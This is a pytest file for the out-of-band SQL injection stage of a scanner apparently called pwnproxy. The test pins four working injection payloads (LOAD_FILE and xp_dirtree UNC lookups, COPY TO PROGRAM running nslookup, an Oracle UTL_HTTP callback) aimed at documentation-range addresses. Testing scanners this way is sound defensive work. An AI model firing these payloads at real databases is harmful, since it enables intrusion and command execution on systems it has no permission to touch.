"""OOBStage must talk to the real callback server and send honest payloads.

Regression (openspec ``oob-public-address``): the stage hardcoded
``http://oob.pwnproxy/<token>`` — a domain that resolves nowhere — into four
payloads, three of them syntactically invalid (a URL spliced into a UNC path,
a URL handed to ``nslookup``). It never produced a true positive. The contract
now is:

* fail-closed with a visible error note when the callback server is not
  running — zero payloads, zero findings;
* the Oracle ``UTL_HTTP.request`` payload carries the real
  ``server.get_callback_url(token)`` URL — the only confirmable payload, and
  the one a confirmed finding reports;
* the SMB/DNS payloads are valid UNC/host attempts toward ``server.host`` on
  channels pwnproxy does not listen on (best effort, never confirmable here);
* no payload ever mentions ``oob.pwnproxy`` again.

The fake replaces the **network** (server + registry + replayer), never the
code under test: the payloads are pinned as exact strings. ``asyncio.sleep``
is patched out because the stage waits 2 s per point for the callback.
"""

from __future__ import annotations

from unittest.mock import AsyncMock, MagicMock, patch

import httpx
import pytest

from pwnproxy.shared.models import Flow
from pwnproxy.shared.scan.params import InjectionPoint
from pwnproxy.shared.scan.stages.sqli_stages import OOBStage

BIND_HOST = "192.0.2.10"  # TEST-NET-1: documentation range, never loopback
BIND_PORT = 19993
CALLBACK_IP = "203.0.113.5"  # TEST-NET-3: the (faked) target that calls back
FAKE_TOKEN = "deadbeefcafe1234"

#: The four payloads the stage must send, exactly (contract from the change).
ORACLE_PAYLOAD = f"' OR UTL_HTTP.request('http://{BIND_HOST}:{BIND_PORT}/{FAKE_TOKEN}')-- "
EXPECTED_PAYLOADS = [
    f"' OR LOAD_FILE('\\\\{BIND_HOST}\\x')-- ",
    f"'; DECLARE @q VARCHAR(8000); EXEC master.dbo.xp_dirtree '\\\\{BIND_HOST}\\x';-- ",
    f"' OR COPY (SELECT '') TO PROGRAM 'nslookup {BIND_HOST}'-- ",
    ORACLE_PAYLOAD,
]


class FakeServer:
    """Stands in for the process-global HTTPCallbackServer."""

    def __init__(self, running: bool = True):
        self._running = running
        self.host = BIND_HOST
        self.port = BIND_PORT

    @property
    def is_running(self) -> bool:
        return self._running

    def get_callback_url(self, token: str) -> str:
        return f"http://{BIND_HOST}:{BIND_PORT}/{token}"


class FakeRegistry:
    """Canary registry with a fixed token; ``confirmed`` fakes a callback hit."""

    def __init__(self, confirmed: bool = False, ip: str = CALLBACK_IP):
        self._confirmed = confirmed
        self._ip = ip
        self._canaries = {}

    def create(self, scan_id: str):
        from pwnproxy.shared.canary import CanaryToken

        tok = CanaryToken(token=FAKE_TOKEN, scan_id=scan_id)
        if self._confirmed:
            tok.callback_received = True
            tok.callback_ip = self._ip
        self._canaries[tok.token] = tok
        return tok

    def get(self, token: str):
        return self._canaries.get(token)

    def cleanup_expired(self) -> int:
        return 0


class RecordingReplayer:
    """Records every raw payload string and answers with a canned 200.

    The shared ``tests.scanners._fake_replayer.FakeReplayer`` parses payloads
    as JSON (pollution scanners); these stages send raw SQL strings, so this
    minimal recorder is the right fake here.
    """

    def __init__(self, status: int = 200, body: str = "<html>ok</html>"):
        self.sent_payloads: list[str] = []
        self._status = status
        self._body = body

    async def replay(self, point, payload, timeout: float = 5.0, evasion_level: str = "none"):
        self.sent_payloads.append(payload)
        return httpx.Response(self._status, content=self._body.encode("utf-8"))

    def build_payload_request(self, point, payload, evasion_level: str = "none"):
        return MagicMock()


def _point() -> InjectionPoint:
    return InjectionPoint(
        name="id", value="1", location="query",
        flow_id="f1", method="GET", url="http://target.com/page?id=1",
        host="target.com", path="/page",
        original_headers={"Host": "target.com"}, original_body=None,
    )


def _flow() -> Flow:
    return Flow(
        id="f1", method="GET", url="http://target.com/page?id=1",
        request_headers={"Host": "target.com"},
    )


@pytest.mark.asyncio
@patch("pwnproxy.shared.scan.stages.sqli_stages.get_server")
@patch("pwnproxy.shared.scan.stages.sqli_stages.get_registry")
async def test_server_not_running_fails_closed_without_sending_anything(mock_reg, mock_server):
    mock_server.return_value = FakeServer(running=False)
    # A confirmed canary must not matter: the stage must not even ask for one.
    mock_reg.return_value = FakeRegistry(confirmed=True)
    replayer = RecordingReplayer()

    result = await OOBStage(replayer).execute(_flow(), [_point()])

    assert (result.findings, result.confirmed_points, replayer.sent_payloads) == ([], set(), [])
    assert result.errors == [
        "OOB callback server not running — SQLi OOB confirmation skipped"
    ]


@pytest.mark.asyncio
@patch("asyncio.sleep", new_callable=AsyncMock)
@patch("pwnproxy.shared.scan.stages.sqli_stages.get_server")
@patch("pwnproxy.shared.scan.stages.sqli_stages.get_registry")
async def test_confirmed_canary_reports_the_oracle_payload_with_the_real_url(
    mock_reg, mock_server, _sleep
):
    mock_server.return_value = FakeServer(running=True)
    mock_reg.return_value = FakeRegistry(confirmed=True)
    replayer = RecordingReplayer()

    result = await OOBStage(replayer).execute(_flow(), [_point()])

    assert len(result.findings) == 1
    finding = result.findings[0]
    assert (
        finding.scanner, finding.technique, finding.severity,
        finding.confidence, finding.payload,
    ) == ("sqli", "oob", "high", "confirmed", ORACLE_PAYLOAD)
    assert f"http://{BIND_HOST}:{BIND_PORT}/{FAKE_TOKEN}" in finding.payload
    assert "oob.pwnproxy" not in finding.payload
    assert CALLBACK_IP in finding.evidence
    assert finding.extra["oob_token"] == FAKE_TOKEN
    assert result.confirmed_points == {("GET", "target.com/page", "id", "query")}


@pytest.mark.asyncio
@patch("asyncio.sleep", new_callable=AsyncMock)
@patch("pwnproxy.shared.scan.stages.sqli_stages.get_server")
@patch("pwnproxy.shared.scan.stages.sqli_stages.get_registry")
async def test_payloads_are_honest_exact_list_without_the_fake_domain(
    mock_reg, mock_server, _sleep
):
    mock_server.return_value = FakeServer(running=True)
    mock_reg.return_value = FakeRegistry(confirmed=False)
    replayer = RecordingReplayer()

    result = await OOBStage(replayer).execute(_flow(), [_point()])

    # Exact list: pins the real URL on the Oracle payload and the valid
    # UNC/nslookup shapes (\\host\x, no scheme, no token) on the other three.
    assert replayer.sent_payloads == EXPECTED_PAYLOADS
    assert all("oob.pwnproxy" not in payload for payload in replayer.sent_payloads)
    assert result.findings == []
